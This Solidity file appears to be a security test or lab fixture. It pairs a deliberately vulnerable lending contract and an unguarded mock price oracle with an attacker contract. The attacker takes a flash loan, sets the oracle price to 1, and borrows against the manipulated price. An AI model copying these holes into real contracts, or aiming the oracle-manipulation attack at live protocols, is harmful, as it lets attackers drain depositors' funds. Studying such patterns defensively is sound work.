// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

interface IPriceOracle {
    function latestAnswer() external view returns (int256);
    function updatedAt() external view returns (uint256);
    function updatePrice(int256 newPrice) external;
}

interface IVictim {
    function deposit() external payable;
    function borrow(uint256 amount) external;
    function getPrice() external view returns (int256);
}

interface IFlashLoanPool {
    function flashLoan(uint256 amount, address borrower) external;
    function repayFlashLoan() external payable;
}

contract MockPriceOracle is IPriceOracle {
    int256 private price;
    uint256 private lastUpdated;

    constructor(int256 _price) {
        price = _price;
        lastUpdated = block.timestamp;
    }

    function latestAnswer() external view returns (int256) {
        return price;
    }

    function updatedAt() external view returns (uint256) {
        return lastUpdated;
    }

    function updatePrice(int256 newPrice) external {
        price = newPrice;
        lastUpdated = block.timestamp;
    }
}

contract FlashLoanOracleVulnerable {
    IPriceOracle public oracle;
    mapping(address => uint256) public deposited;

    constructor(address _oracle) {
        oracle = IPriceOracle(_oracle);
    }

    function deposit() external payable {
        deposited[msg.sender] += msg.value;
    }

    function borrow(uint256 amount) external {
        int256 price = oracle.latestAnswer();
            require(price > 0, "Oracle price invalid");
            require(block.timestamp - oracle.updatedAt() <= 1 hours, "Stale oracle data");
        uint256 collateralRequired = amount * uint256(price) / 1e18;
        require(deposited[msg.sender] >= collateralRequired, "insufficient collateral");

        (bool success, ) = payable(msg.sender).call{value: amount}("");
        require(success, "borrow failed");

        deposited[msg.sender] -= collateralRequired;
    }

    function getPrice() external view returns (int256) {
        return oracle.latestAnswer();
    }
}

contract FlashLoanPool {
    uint256 public balance;
    address public activeBorrower;
    uint256 public activeLoanAmount;

    function deposit() external payable {
        balance += msg.value;
    }

    function flashLoan(uint256 amount, address borrower) external {
        require(balance >= amount, "insufficient pool balance");
        balance -= amount;
        activeBorrower = borrower;
        activeLoanAmount = amount;

        (bool success, ) = payable(borrower).call{value: amount}("");
        require(success, "loan failed");
    }

    function repayFlashLoan() external payable {
        require(msg.sender == activeBorrower, "only active borrower");
        require(msg.value >= activeLoanAmount, "must repay loan");
        balance += msg.value;
        activeBorrower = address(0);
        activeLoanAmount = 0;
    }
}

contract FlashLoanOracleAttacker {
    address public pool;
    address public victim;
    address public oracle;

    constructor(address _pool, address _victim, address _oracle) {
        pool = _pool;
        victim = _victim;
        oracle = _oracle;
    }

    receive() external payable {}

    function launchAttack(uint256 loanAmount, uint256 borrowAmount, uint256 depositAmount) external payable {
        require(msg.value >= depositAmount, "insufficient funds");

        IFlashLoanPool(pool).flashLoan(loanAmount, address(this));
        IPriceOracle(oracle).updatePrice(1);

        IVictim(victim).deposit{value: depositAmount}();
        IVictim(victim).borrow(borrowAmount);

        IFlashLoanPool(pool).repayFlashLoan{value: loanAmount}();
    }
}
